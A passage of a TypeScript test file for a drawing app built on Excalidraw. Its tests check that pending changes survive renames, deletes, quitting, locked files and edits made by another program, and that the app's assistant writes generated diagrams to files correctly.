    await t.open(one);
    const result = t.drawings.rename(one, "/a", "two.excalidraw").catch((error: unknown) => error);
    await renameAsked();
    await t.pane.guest()!.save(scene("one", "during"));
    renaming.open();
    expect(await result).toBe("destination already exists");
    await written();
    expect([onDisk(OLD), onDisk("/a/two.excalidraw")]).toEqual([["one", "during"], ["two"]]);
    await t.pane.guest()!.save(scene("one", "after"));
    await written();
    expect(onDisk(OLD)).toEqual(["one", "after"]);
  });

  it("a change that could not be written goes to the new name", async () => {
    let locked = true;
    before = (command) => { if (command === "write_file" && locked) throw "locked"; };
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "kept"));
    await written();
    locked = false;
    // Only the queue: the pane would write it again when its canvas closes.
    await drawingFiles.relocate([{ from: OLD, to: NEW }], async () => { moveOnDisk(OLD, NEW); });
    await settle();
    expect([onDisk(OLD), onDisk(NEW)]).toEqual([null, ["one", "kept"]]);
  });

  it("two renames in a row leave only the last name", async () => {
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "last"));
    void t.drawings.rename(one, "/a", "new.excalidraw");
    void t.drawings.rename(file("new.excalidraw"), "/a", "newest.excalidraw");
    await settle();
    await written();
    expect([onDisk(OLD), onDisk(NEW), onDisk("/a/newest.excalidraw")]).toEqual([null, null, ["one", "last"]]);
  });

  it("a canvas that is still on screen after the rename writes to the new name", async () => {
    const host = document.body.appendChild(document.createElement("div"));
    disposers.push(render(() => createComponent(ExcalidrawFrame, { filePath: OLD }), host));
    await settle();
    const { save } = host.querySelector("z-frame") as unknown as Guest;
    // The file is renamed, and no pane has taken the new name yet.
    await drawingFiles.relocate([{ from: OLD, to: NEW }], async () => { moveOnDisk(OLD, NEW); });
    await save(scene("one", "after"));
    await written();
    expect([onDisk(OLD), onDisk(NEW)]).toEqual([null, ["one", "after"]]);
  });

  it("a rename reaches the drawing shown in the other pane", async () => {
    const t = await app();
    t.paneManager.splitFromActive();
    await settle();
    const other = t.show(1);
    await t.open(one);
    await other.guest()!.save(scene("one", "last"));
    t.paneManager.setActivePane(0);
    await settle();
    void t.drawings.rename(one, "/a", "new.excalidraw");
    await settle();
    await other.guest()!.save(scene("one", "last", "after"));
    await written();
    expect([onDisk(OLD), onDisk(NEW)]).toEqual([null, ["one", "last", "after"]]);
  });

  it("a deleted drawing does not come back, with a change before, during and after", async () => {
    const deleting = gate();
    const t = await app();
    await t.open(one);
    const { save } = t.pane.guest()!;
    await save(scene("one", "before"));
    before = (command) => (command === "trash_path" ? deleting.promise : undefined);
    void t.drawings.delete(one, "/a");
    await settle();
    await save(scene("one", "during"));
    await written();
    deleting.open();
    await settle();
    await save(scene("one", "after"));
    await written();
    expect(onDisk(OLD)).toBeNull();
  });

  it("a deleted drawing does not come back from the other pane, and the same name can be used again", async () => {
    const t = await app();
    t.paneManager.splitFromActive();
    await settle();
    const other = t.show(1);
    await t.open(one);
    t.paneManager.setActivePane(0);
    await settle();
    void t.drawings.delete(one, "/a");
    await settle();
    await other.guest()!.save(scene("ghost"));
    await written();
    expect(onDisk(OLD)).toBeNull();
    disk.set(OLD, "");
    await t.open(one);
    await t.pane.guest()!.save(scene("new"));
    await written();
    expect(onDisk(OLD)).toEqual(["new"]);
  });

  it("a delete that fails keeps the change made meanwhile", async () => {
    const deleting = gate();
    before = (command) => (command === "trash_path" ? deleting.promise.then(() => { throw "no trash"; }) : undefined);
    const t = await app();
    await t.open(one);
    const result = t.drawings.delete(one, "/a").catch((error: unknown) => error);
    await settle();
    await t.pane.guest()!.save(scene("one", "during"));
    deleting.open();
    expect(await result).toBe("no trash");
    await written();
    expect(onDisk(OLD)).toEqual(["one", "during"]);
  });
});

// Two canvases show the file while it is renamed, and one of them still has the
// old name: the same file open through two nested workspaces.
describe("changes under both names of a file that is being renamed", () => {
  /** Renames /OLD to /NEW. `during` runs between the rename and its end. */
  async function renaming(during: (old: (text: string) => void, fresh: (text: string) => void, save: (path: string) => void) => Promise<void> | void) {
    const files = new Map([["/OLD", "saved"]]);
    const log: string[] = [];
    const queue = createDrawingFiles({
      read: async (path) => files.get(path)!,
      write: async (path, content) => { log.push(path); files.set(path, content); },
    });
    const old = queue.open("/OLD", () => {});
    void queue.relocate([{ from: "/OLD", to: "/NEW" }], async () => {
      files.set("/NEW", files.get("/OLD")!);
      files.delete("/OLD");
      const fresh = queue.open("/NEW", () => {});
      await during(old.change, fresh.change, (path) => void queue.saveFile(path));
    });
    await written();
    await written();
    return { files: [...files], log };
  }

  for (const [when, wait] of [["at once", 5], ["after the write delay", 450]] as const) {
    it(`the newer one stays, ${when}: under the new name`, async () => {
      const { files } = await renaming(async (old, fresh) => {
        old("older");
        await new Promise((resolve) => setTimeout(resolve, wait));
        fresh("newer");
        await new Promise((resolve) => setTimeout(resolve, wait));
      });
      expect(files).toEqual([["/NEW", "newer"]]);
    });

    it(`the newer one stays, ${when}: under the old name`, async () => {
      const { files } = await renaming(async (old, fresh) => {
        fresh("older");
        await new Promise((resolve) => setTimeout(resolve, wait));
        old("newer");
        await new Promise((resolve) => setTimeout(resolve, wait));
      });
      expect(files).toEqual([["/NEW", "newer"]]);
    });
  }

  it("a change made just before the rename ends is written, once", async () => {
    expect(await renaming((old) => old("last"))).toEqual({ files: [["/NEW", "last"]], log: ["/NEW"] });
  });

  it("Save during the rename does not bring the old name back", async () => {
    const result = await renaming(async (old, _fresh, save) => {
      old("last");
      save("/OLD");
      await new Promise((resolve) => setTimeout(resolve, 5));
    });
    expect(result).toEqual({ files: [["/NEW", "last"]], log: ["/NEW"] });
  });

  it("holds in random orders of changes, renames, closes, Save and locked files", async () => {
    // Its own clock: the fake timers are much slower for this many steps.
    let now = 0;
    let ids = 0;
    let timers: { id: number; at: number; run: () => void }[] = [];
    vi.stubGlobal("setTimeout", (run: () => void, ms = 0) => { timers.push({ id: ++ids, at: now + ms, run }); return ids; });
    vi.stubGlobal("clearTimeout", (id: number) => { timers = timers.filter((timer) => timer.id !== id); });
    const microtasks = async () => { for (let i = 0; i < 30; i += 1) await Promise.resolve(); };
    const advance = async (ms: number) => {
      const end = now + ms;
      await microtasks();
      for (;;) {
        timers.sort((a, b) => a.at - b.at || a.id - b.id);
        if (!timers[0] || timers[0].at > end) break;
        const timer = timers.shift()!;
        now = timer.at;
        timer.run();
        await microtasks();
      }
      now = end;
    };
    const sleep = (ms: number) => new Promise<void>((resolve) => { setTimeout(resolve, ms); });

    async function run(seed: number) {
      let state = seed;
      const random = () => { state = (Math.imul(state, 48_271) >>> 0) % 2_147_483_647 || 1; return state / 2_147_483_647; };
      for (let i = 0; i < 5; i += 1) random();
      const int = (below: number) => Math.floor(random() * below);
      let path = "/0";
      let last = "saved";
      let told = false;
      let locked = random() < 0.3;
      let writing = 0;
      const files = new Map([[path, last]]);
      const problems: string[] = [];
      const queue = createDrawingFiles({
        read: async (from) => files.get(from)!,
        write: async (to, content) => {
          if ((writing += 1) > 1) problems.push("two writes at once");
          await sleep(int(40));
          writing -= 1;
          if (locked && random() < 0.4) throw "locked";
          files.set(to, content);
        },
      });
      const canvases: ReturnType<typeof queue.open>[] = [];
      const open = () => canvases.push(queue.open(path, () => { told = true; }));
      open();
      open();
      for (let step = 1; step <= 30; step += 1) {
        const action = random();
        if (action < 0.6) {
          told = false;
          canvases[int(canvases.length)]!.change(last = `${seed}.${step}`);
        } else if (action < 0.8) {
          const [from, to, fails] = [path, `/${step}`, random() < 0.2];
          void queue.relocate([{ from, to }], async () => {
            await sleep(int(30));
            if (fails || !files.has(from)) throw "no";
            files.set(to, files.get(from)!);
            files.delete(from);
            path = to;
            // One pane follows at once; the other still has the old name.
            canvases.shift()!.close();
            open();
            await sleep(int(500));
          }).catch(() => {});
        } else if (action < 0.9) {
          canvases.shift()!.close();
          open();
        } else {
          void queue.saveFile(path);
        }
        await advance([0, 1, 5, 20, 100, 401][int(6)]!);
      }
      locked = false;
      await advance(20_000);
      for (const canvas of canvases) canvas.close();
      await advance(5_000);
      if (files.size !== 1 || !files.has(path)) problems.push(`files ${[...files.keys()]}, the name is ${path}`);
      if (!told && files.get(path) !== last) problems.push(`the file has ${files.get(path)}, the last change is ${last}`);
      return problems;
    }
    for (let seed = 1; seed <= 300; seed += 1) expect(await run(seed), `seed ${seed}`).toEqual([]);
  }, 30_000);
});

describe("quitting", () => {
  it("writes the pending change of every open drawing before the process ends", async () => {
    const t = await app();
    t.paneManager.splitFromActive();
    await settle();
    const other = t.show(1);
    await t.open(one);
    t.paneManager.setActivePane(0);
    await settle();
    await t.open(two);
    await other.guest()!.save(scene("one", "last"));
    await t.pane.guest()!.save(scene("two", "last"));
    const atExit: unknown[] = [];
    void quitAfterSavingDrawings(async (code) => { atExit.push(code, onDisk("/a/one.excalidraw"), onDisk("/a/two.excalidraw")); });
    // The page reports a change up to 80 ms after it was made.
    await pass(80);
    await t.pane.guest()!.save(scene("two", "last", "from the page"));
    await pass(200);
    expect(atExit).toEqual([0, ["one", "last"], ["two", "last", "from the page"]]);
  });

  it("waits for the write of a drawing whose tab was just closed", async () => {
    const writing = gate();
    before = (command) => (command === "write_file" ? writing.promise : undefined);
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "last"));
    await t.open(two);
    const exit = vi.fn(async () => {});
    void quitAfterSavingDrawings(exit);
    await pass(500);
    expect(exit).not.toHaveBeenCalled();
    writing.open();
    await settle();
    expect([exit.mock.calls, onDisk("/a/one.excalidraw")]).toEqual([[[0]], ["one", "last"]]);
  });

  it("ends after two seconds when a write hangs", async () => {
    const writing = gate();
    before = (command) => (command === "write_file" ? writing.promise : undefined);
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "last"));
    const exit = vi.fn(async () => {});
    void quitAfterSavingDrawings(exit);
    await pass(1_950);
    expect(exit).not.toHaveBeenCalled();
    await pass(50);
    expect(exit.mock.calls).toEqual([[0]]);
    // The queue is shared by the tests of this file.
    writing.open();
  });

  it("ends when a write fails, and at once when nothing is open", async () => {
    const quiet = vi.fn(async () => {});
    void quitAfterSavingDrawings(quiet);
    await pass(1);
    expect(quiet.mock.calls).toEqual([[0]]);
    before = (command) => { if (command === "write_file") throw "locked"; };
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "last"));
    const exit = vi.fn(async () => {});
    void quitAfterSavingDrawings(exit);
    await pass(2_000);
    expect(exit.mock.calls).toEqual([[0]]);
    expect(t.saveErrors).toEqual([["/a/one.excalidraw", "locked"]]);
  });
});

describe("what stays as it was", () => {
  it("changes in a row are written once, 400 ms after the last one", async () => {
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "a"));
    await pass(300);
    await t.pane.guest()!.save(scene("one", "a", "b"));
    await pass(390);
    expect(writes()).toEqual([]);
    await pass(20);
    expect([onDisk("/a/one.excalidraw"), writes().length]).toEqual([["one", "a", "b"], 1]);
  });

  it("a write that fails once is tried again, and an older one never lands over a newer one", async () => {
    const slow = gate();
    let attempts = 0;
    before = (command) => {
      if (command !== "write_file") return;
      attempts += 1;
      if (attempts === 1) throw "locked";
      if (attempts === 2) return slow.promise;
    };
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "older"));
    await pass(810);
    expect(attempts).toBe(2);
    await t.pane.guest()!.save(scene("one", "newer"));
    await pass(1_000);
    slow.open();
    await settle();
    await written();
    expect([onDisk("/a/one.excalidraw"), t.saveErrors]).toEqual([["one", "newer"], []]);
  });

  it("Save writes a pending change at once, and nothing when there is none", async () => {
    const t = await app();
    await t.open(one);
    await drawingFiles.saveFile("/a/one.excalidraw");
    await t.pane.guest()!.save(scene("one", "drawn"));
    void drawingFiles.saveFile("/a/one.excalidraw");
    await pass(1);
    expect(onDisk("/a/one.excalidraw")).toEqual(["one", "drawn"]);
    await written();
    expect(writes()).toEqual(["/a/one.excalidraw"]);
  });

  for (const [what, retry] of [
    ["Save", () => drawingFiles.saveFile("/a/one.excalidraw")],
    ["quitting", () => quitAfterSavingDrawings(async () => {})],
  ] as const) {
    it(`a write that fails twice is tried again by ${what}`, async () => {
      let locked = true;
      before = (command) => { if (command === "write_file" && locked) throw "locked"; };
      const t = await app();
      await t.open(one);
      await t.pane.guest()!.save(scene("one", "kept"));
      await written();
      expect([t.saveErrors, onDisk("/a/one.excalidraw")]).toEqual([[["/a/one.excalidraw", "locked"]], ["one"]]);
      locked = false;
      void retry();
      await pass(200);
      expect(onDisk("/a/one.excalidraw")).toEqual(["one", "kept"]);
      // It is on disk now: nothing is left to write.
      const count = writes().length;
      void retry();
      await written();
      expect(writes().length).toBe(count);
    });
  }

  it("a drawing closed while its file is locked shows the strokes when it opens again, and is saved when the lock ends", async () => {
    let locked = true;
    before = (command) => { if (command === "write_file" && locked) throw "locked"; };
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "refused"));
    await written();
    await t.open(two);
    await written();
    expect(t.saveErrors.length).toBe(2);
    await t.open(one);
    expect(t.pane.shapes()).toEqual(["one", "refused"]);
    await t.open(two);
    locked = false;
    await pass(6_000);
    expect(onDisk("/a/one.excalidraw")).toEqual(["one", "refused"]);
  });

  it("a write that fails twice is reported, and closing the drawing tries again", async () => {
    let locked = true;
    before = (command) => { if (command === "write_file" && locked) throw new Error("locked"); };
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "kept"));
    await written();
    expect([t.saveErrors, onDisk("/a/one.excalidraw")]).toEqual([[["/a/one.excalidraw", "locked"]], ["one"]]);
    locked = false;
    await t.open(two);
    await written();
    expect(onDisk("/a/one.excalidraw")).toEqual(["one", "kept"]);
  });

  it("a drawing opened again while its change is being written shows the change", async () => {
    const writing = gate();
    before = (command) => (command === "write_file" ? writing.promise : undefined);
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "last"));
    await t.open(two);
    await t.open(one);
    expect(t.pane.shapes()).toEqual(["one", "last"]);
    writing.open();
    await written();
    expect(onDisk("/a/one.excalidraw")).toEqual(["one", "last"]);
  });

  it("a scratch drawing starts from the scene in memory, reports each change and never touches the disk", async () => {
    const onScene = vi.fn();
    const host = document.body.appendChild(document.createElement("div"));
    disposers.push(render(() => createComponent(ExcalidrawFrame, {
      filePath: "scratch://one.excalidraw", ephemeral: true, initialScene: scene("draft"), onScene,
    }), host));
    await settle();
    const guest = host.querySelector("z-frame") as unknown as Guest;
    expect(guest.drawingData).toEqual({ ...scene("draft"), files: MARKED, from: "disk" });
    await guest.save(scene("draft", "drawn"));
    await written();
    expect(onScene.mock.calls).toEqual([[scene("draft", "drawn")]]);
    expect(invoke).not.toHaveBeenCalled();
  });

  it("the assistant writes a generated diagram into a new, an empty and a valid file", async () => {
    const created: string[] = [];
    const generate = (path: string, mode: "append" | "replace-all") =>
      writeGeneratedDrawing({ absPath: path, rel: path.slice(3), root: "/a" }, { elements: [{ id: "g", x: 0, y: 0, width: 1, height: 1 }] }, mode, {
        readFileByPath: async (root, rel) => disk.get(`${root}/${rel}`) ?? null,
        createFile: async (root, rel) => { created.push(`${root}/${rel}`); },
        writeFile: async (to, content) => { disk.set(to, content); },
      });
    disk.set("/a/empty.excalidraw", "");
    disk.set("/a/one.excalidraw", JSON.stringify({ elements: [{ id: "one", x: 0, y: 0, width: 1, height: 1 }] }));
    expect(await generate("/a/fresh.excalidraw", "append")).toEqual({ ok: true, created: true, elements: 1 });
    expect(await generate("/a/empty.excalidraw", "append")).toEqual({ ok: true, created: false, elements: 1 });
    expect(await generate("/a/one.excalidraw", "append")).toEqual({ ok: true, created: false, elements: 2 });
    expect(await generate("/a/two.excalidraw", "replace-all")).toEqual({ ok: true, created: false, elements: 1 });
    expect(created).toEqual(["/a/fresh.excalidraw"]);
    expect(onDisk("/a/one.excalidraw")![0]).toBe("one");
    expect(onDisk("/a/two.excalidraw")).toEqual(["g"]);
  });
});

describe("another program writes the file of an open drawing (MRK-249)", () => {
  const PATH = "/a/one.excalidraw";
  /** What the watcher does (app.tsx, `refreshWatchedFiles`). */
  const event = (path = PATH) => drawingFiles.changedOnDisk((other) => other === path);
  const outside = (content: string, path = PATH) => {
    disk.set(path, content);
    event(path);
  };
  const isHeld = (path = PATH) => drawingFiles.isHeld(path);

  /** The page of a drawing: it takes the scenes it gets, and tells of a stroke 80 ms
   *  after it, as the real one. `getScene` answers with what is on its canvas, and each
   *  report has the pictures of the last scene that the canvas took. */
  function pageOf(guest: Guest | null) {
    if (!guest) throw new Error("no page");
    const { save } = guest;
    let given = guest.drawingData as Scene | undefined;
    let timer: ReturnType<typeof setTimeout> | undefined;
    let told = (given?.elements ?? []).map((shape) => (shape as { id: string }).id);
    let sent: { at: number; before: string[] }[] = [];
    const page = {
      canvas: given?.elements ?? [],
      pictures: { ...given?.files } as Record<string, unknown>,
      /** How long a scene is on its way to the canvas, in ms. */
      delay: 0,
      appState: {
        cursorButton: "up", newElement: null, multiElement: null, editingTextElement: null,
        viewBackgroundColor: "#ffffff", gridSize: 20, gridStep: 5, gridModeEnabled: false, ...given?.appState,
      } as Record<string, unknown>,
      /** Every scene that it got from now on. */
      given: [] as Scene[],
      asked: 0,
      stroke(...ids: string[]) {
        page.draw([...page.canvas, ...ids.map((id) => ({ id }))]);
      },
      /** The person changes a shape that is there. */
      edit(id: string, change: object) {
        page.draw(page.canvas.map((shape) => (shape as { id: string }).id === id ? { ...shape as object, ...change } : shape));
      },
      draw(canvas: readonly unknown[]) {
        page.canvas = [...canvas];
        clearTimeout(timer);
        timer = setTimeout(page.tell, 80);
      },
      /** Of the settings, it tells them all, and always with the shapes. */
      tell() {
        const { viewBackgroundColor, gridSize, gridStep, gridModeEnabled } = page.appState;
        clearTimeout(timer);
        sent.push({ at: Date.now(), before: told });
        told = page.ids();
        void save({ elements: page.canvas, appState: { viewBackgroundColor, gridSize, gridStep, gridModeEnabled }, files: page.pictures });
      },
      /** The canvas takes a scene. What the person drew in the last 300 ms stays on top of
       *  it, and is told again (`applyWaiting` and `mergeScene` of the page). */
      take(next: Scene) {
        const known = sent.find(({ at }) => at > Date.now() - 300)?.before ?? told;
        const mine = page.delay ? page.canvas.filter((shape) => !known.includes((shape as { id: string }).id)) : [];
        page.canvas = next.elements ?? [];
        page.pictures = { ...next.files };
        // What it is not told stays.
        Object.assign(page.appState, next.appState);
        told = page.ids();
        sent = [];
        if (mine.length > 0) page.draw([...page.canvas, ...mine]);
      },
      settings() {
        const { viewBackgroundColor, gridSize, gridStep, gridModeEnabled } = page.appState;
        return { viewBackgroundColor, gridSize, gridStep, gridModeEnabled };
      },
      ids: () => page.canvas.map((shape) => (shape as { id: string }).id),
    };
    Object.defineProperty(guest, "drawingData", {
      configurable: true,
      get: () => given,
      set(next: Scene | undefined) {
        given = next;
        // The frame does not deliver an `undefined`.
        if (!next) return;
        page.given.push(next);
        if (page.delay === 0) return page.take(next);
        // Only the last one that waits is taken.
        setTimeout(() => { if (given === next) page.take(next); }, page.delay);
      },
    });
    guest.getScene = async () => {
      page.asked += 1;
      return { elements: page.canvas, appState: page.appState };
    };
    return page;
  }

  async function opened() {
    const t = await app();
    await t.open(one);
    return { t, page: pageOf(t.pane.guest()) };
  }

  it("with nothing unsaved, the board shows it, and nothing is written", async () => {
    const { page } = await opened();
    outside(text("theirs"));
    await written();
    expect([page.ids(), page.given.length, isHeld(), writes()]).toEqual([["theirs"], 1, false, []]);
    // The next stroke is over the new file.
    page.stroke("mine");
    await written();
    expect([onDisk(PATH), isHeld()]).toEqual([["theirs", "mine"], false]);
  });

  describe("a stroke at the same moment is not lost", () => {
    /** The rule of MRK-198: the file and the board stay, and the person chooses. */
    const expectChoice = (page: ReturnType<typeof pageOf>, ...mine: string[]) => {
      expect([page.ids(), page.given.length, onDisk(PATH), isHeld()]).toEqual([mine, 0, ["theirs"], true]);
      expect(drawingFiles.heldChanges().map(({ scene: held }) => JSON.parse(held).elements)).toEqual([mine.map((id) => ({ id }))]);
      expect(writes()).toEqual([]);
      drawingFiles.replaced(PATH);
    };

    it("the page did not tell it yet when the file changes", async () => {
      const { page } = await opened();
      page.stroke("mine");
      outside(text("theirs"));
      await written();
      expectChoice(page, "one", "mine");
    });

    it("it comes while the app waits for the page", async () => {
      const { page } = await opened();
      outside(text("theirs"));
      await pass(60);
      expect(page.asked).toBe(1);
      page.stroke("mine");
      await written();
      expectChoice(page, "one", "mine");
    });

    it("the page tells one from before in the middle of the wait", async () => {
      const { page } = await opened();
      page.stroke("mine");
      await pass(40);
      outside(text("theirs"));
      await written();
      expectChoice(page, "one", "mine");
    });

    it("the app has it, and did not write it", async () => {
      const { page } = await opened();
      page.stroke("mine");
      await pass(100);
      outside(text("theirs"));
      await written();
      expectChoice(page, "one", "mine");
    });

    describe("it changes a shape that is there", () => {
      const label = { id: "one", type: "text", x: 0, strokeColor: "#1e1e1e", text: "before" };
      for (const [what, change] of [
        ["moves it", { x: 50 }], ["gives it another colour", { strokeColor: "#e03131" }], ["edits its text", { text: "after" }],
      ] as const) {
        const start = async () => {
          disk.set(PATH, JSON.stringify({ ...scene(), elements: [label] }));
          return opened();
        };
        const expectMine = (page: ReturnType<typeof pageOf>) => {
          expect([page.canvas, page.given, onDisk(PATH), isHeld()]).toEqual([[{ ...label, ...change }], [], ["theirs"], true]);
          expect(drawingFiles.heldChanges().map(({ scene: held }) => JSON.parse(held).elements)).toEqual([[{ ...label, ...change }]]);
          drawingFiles.replaced(PATH);
        };

        it(`${what}, before the file changes`, async () => {
          const { page } = await start();
          page.edit("one", change);
          outside(text("theirs"));
          await written();
          expectMine(page);
        });

        it(`${what}, while the app waits for the page`, async () => {
          const { page } = await start();
          outside(text("theirs"));
          await pass(60);
          page.edit("one", change);
          await written();
          expectMine(page);
        });
      }
    });

    it("the board took the file first: the stroke goes on top of it", async () => {
      const { page } = await opened();
      outside(text("theirs"));
      await pass(130);
      expect(page.ids()).toEqual(["theirs"]);
      page.stroke("mine");
      await written();
      expect([onDisk(PATH), isHeld(), page.given.length]).toEqual([["theirs", "mine"], false, 1]);
    });

    it("a stroke while the notice is open, and another change of the file: the board stays", async () => {
      const { page } = await opened();
      page.stroke("mine");
      outside(text("first"));
      await written();
      expect(isHeld()).toBe(true);
      outside(text("theirs"));
      await written();
      expectChoice(page, "one", "mine");
    });
  });

  describe("something is in the hand of the person: the board waits, and takes the file after it", () => {
    for (const [what, busy, free] of [
      ["a pointer that is down", { cursorButton: "down" }, { cursorButton: "up" }],
      ["a shape", { newElement: { id: "x" } }, { newElement: null }],
      ["a line of several points", { multiElement: { id: "x" } }, { multiElement: null }],
      ["a text that is being typed", { editingTextElement: { id: "x" } }, { editingTextElement: null }],
    ] as const) {
      it(what, async () => {
        const { page } = await opened();
        Object.assign(page.appState, busy);
        outside(text("theirs"));
        await pass(3_000);
        expect([page.ids(), page.given.length]).toEqual([["one"], 0]);
        // It ends with nothing drawn: no event and no report come after that.
        Object.assign(page.appState, free);
        await written();
        expect([page.ids(), isHeld()]).toEqual([["theirs"], false]);
      });
    }

    it("it begins during the wait for the page", async () => {
      const { page } = await opened();
      outside(text("theirs"));
      await pass(60);
      page.appState.cursorButton = "down";
      await pass(3_000);
      expect(page.given).toEqual([]);
      page.appState.cursorButton = "up";
      await written();
      expect(page.ids()).toEqual(["theirs"]);
    });

    it("it ends in a stroke: the person chooses", async () => {
      const { page } = await opened();
      page.appState.cursorButton = "down";
      outside(text("theirs"));
      await pass(1_000);
      page.appState.cursorButton = "up";
      page.stroke("mine");
      await written();
      expect([page.ids(), page.given.length, onDisk(PATH), isHeld()]).toEqual([["one", "mine"], 0, ["theirs"], true]);
      drawingFiles.replaced(PATH);
    });
  });

  it("our own save gives the board nothing, also while it is being written", async () => {
    const { page } = await opened();
    const writing = gate();
    before = (command) => (command === "write_file" ? writing.promise : undefined);
    page.stroke("mine");
    await pass(600);
    event();
    await pass(300);
    writing.open();
    await settle();
    event();
    await written();
    expect([onDisk(PATH), page.given, page.asked, isHeld()]).toEqual([["one", "mine"], [], 0, false]);
  });

  it("the file changes right after our write, before the write ends: the board takes it", async () => {
    const { page } = await opened();
    const ending = gate();
    const system = invoke.getMockImplementation()!;
    invoke.mockImplementation(async (command, args) => {
      const answer = await system(command, args);
      if (command === "write_file") await ending.promise;
      return answer;
    });
    page.stroke("mine");
    await pass(600);
    expect(onDisk(PATH)).toEqual(["one", "mine"]);
    outside(text("theirs"));
    await pass(300);
    ending.open();
    await written();
    expect([page.ids(), onDisk(PATH), isHeld()]).toEqual([["theirs"], ["theirs"], false]);
  });

  it("the file has the old text again, and our stroke is written, before the page answers: the board keeps the stroke", async () => {
    const { t, page } = await opened();
    const guest = t.pane.guest()!;
    const answer = guest.getScene!;
    const slow = gate();
    page.stroke("mine");
    guest.getScene = async () => {
      const found = await answer();
      if (page.asked > 1) await slow.promise;
      return found;
    };
    outside(text("theirs"));
    await pass(60);
    disk.set(PATH, text("one"));
    await pass(1_000);
    expect(onDisk(PATH)).toEqual(["one", "mine"]);
    slow.open();
    await written();
    expect([page.given, page.ids(), isHeld()]).toEqual([[], ["one", "mine"], false]);
  });

  describe("before the page answers", () => {
    /** A canvas whose page answers when the test says so. */
    async function asking() {
      const answer = gate();
      const follow = vi.fn();
      const canvas = drawingFiles.open(PATH, () => {}, () => {}, {
        ask: async () => { await answer.promise; return "settled"; }, follow,
      });
      await canvas.read();
      outside(text("theirs"));
      await settle();
      return { canvas, answer, follow };
    }

    it("a stroke goes to the new name of the file: the canvas keeps it, and the person chooses", async () => {
      const { canvas, answer, follow } = await asking();
      canvas.change(text("one", "mine"));
      // The disk is slow for the save of the new name: the stroke is still waiting.
      const reading = gate();
      await drawingFiles.relocate([{ from: PATH, to: "/a/new.excalidraw" }], async () => {
        moveOnDisk(PATH, "/a/new.excalidraw");
        before = (command) => (command === "read_file" ? reading.promise : undefined);
      });
      answer.open();
      await settle();
      expect(follow).not.toHaveBeenCalled();
      reading.open();
      await written();
      expect([follow.mock.calls, onDisk("/a/new.excalidraw"), isHeld("/a/new.excalidraw")]).toEqual([[], ["theirs"], true]);
      canvas.close();
      await written();
      drawingFiles.replaced("/a/new.excalidraw");
    });

    it("the canvas is closed: it gets nothing", async () => {
      const { canvas, answer, follow } = await asking();
      canvas.close();
      answer.open();
      await written();
      expect(follow).not.toHaveBeenCalled();
    });

    it("nothing happens: it gets the file, once", async () => {
      const { canvas, answer, follow } = await asking();
      answer.open();
      await written();
      expect(follow.mock.calls).toEqual([[scene("theirs")]]);
      canvas.close();
    });
  });

  it("the view, the theme and the selection stay of the person; the background and the grid are of the file", async () => {
    const { page } = await opened();
    const settings = { viewBackgroundColor: "#ffc9c9", gridSize: 10, gridStep: 2, gridModeEnabled: true };
    outside(JSON.stringify({
      ...scene("theirs"),
      appState: { ...settings, scrollX: 900, scrollY: -40, zoom: { value: 3 }, theme: "dark", selectedElementIds: { theirs: true } },
    }));
    await written();
    expect(page.given.map(({ appState }) => appState)).toEqual([settings]);
    // The next stroke writes the settings of the board: with none in the file, they must
    // not be the ones of the older file.
    outside(text("plain"));
    await written();
    expect(page.settings()).toEqual({ viewBackgroundColor: "#ffffff", gridSize: 20, gridStep: 5, gridModeEnabled: false });
  });

  it("a background that the person chose, with no stroke, is an edit and gets to the file; the one of the file is not", async () => {
    const onEdit = vi.fn();
    const host = document.body.appendChild(document.createElement("div"));
    disposers.push(render(() => createComponent(ExcalidrawFrame, { filePath: PATH, onEdit }), host));
    await settle();
    const page = pageOf(host.querySelector("z-frame") as unknown as Guest);
    page.tell();
    await written();
    outside(JSON.stringify({ ...scene("theirs"), appState: { viewBackgroundColor: "#ffc9c9" } }));
    await written();
    page.tell();
    await written();
    expect([onEdit.mock.calls.length, page.appState.viewBackgroundColor, onDisk(PATH)]).toEqual([0, "#ffc9c9", ["theirs"]]);
    page.appState.viewBackgroundColor = "#a5d8ff";
    page.tell();
    await written();
    expect([onEdit.mock.calls.length, onDisk(PATH), (JSON.parse(disk.get(PATH)!) as Scene).appState]).toEqual([1, ["theirs"], { viewBackgroundColor: "#a5d8ff", gridSize: 20, gridStep: 5, gridModeEnabled: false }]);
  });

  it("the grid alone, with nothing drawn, is an edit and gets to the file", async () => {
    const onEdit = vi.fn();
    const host = document.body.appendChild(document.createElement("div"));
    disposers.push(render(() => createComponent(ExcalidrawFrame, { filePath: PATH, onEdit }), host));
    await settle();
    const page = pageOf(host.querySelector("z-frame") as unknown as Guest);
    page.appState.gridModeEnabled = true;
    page.tell();
    await written();
    expect([onEdit.mock.calls.length, onDisk(PATH), (JSON.parse(disk.get(PATH)!) as Scene).appState]).toEqual([1, ["one"], { viewBackgroundColor: "#ffffff", gridSize: 20, gridStep: 5, gridModeEnabled: true }]);
  });

  it("the grid of another program", async () => {
    const withGrid = (id: string, appState: Record<string, unknown>) => JSON.stringify({ ...scene(id), appState });
    const { page } = await opened();
    const grid = () => {
      const { gridSize, gridStep, gridModeEnabled } = (JSON.parse(disk.get(PATH)!) as Scene).appState!;
      return [gridSize, gridStep, gridModeEnabled];
    };
    // It goes on the canvas, and stays with the next stroke.
    outside(withGrid("theirs", { gridSize: 40, gridModeEnabled: true }));
    await written();
    page.stroke("mine");
    await written();
    expect([onDisk(PATH), grid()]).toEqual([["theirs", "mine"], [40, 5, true]]);
    // A file with none has the one of a new canvas, and not the one of before.
    outside(withGrid("none", {}));
    await written();
    page.stroke("last");
    await written();
    expect([onDisk(PATH), grid()]).toEqual([["none", "last"], [20, 5, false]]);
  });

  it("a drawing that was only opened is never written, whatever its grid has", async () => {
    for (const grid of [{ gridSize: null }, { gridSize: "40" }, { gridStep: "5" }, { gridModeEnabled: 1 }, {}] as const) {
      const t = await app();
      disk.set(PATH, JSON.stringify({ ...scene("one"), appState: grid }));
      await t.open(one);
      await written();
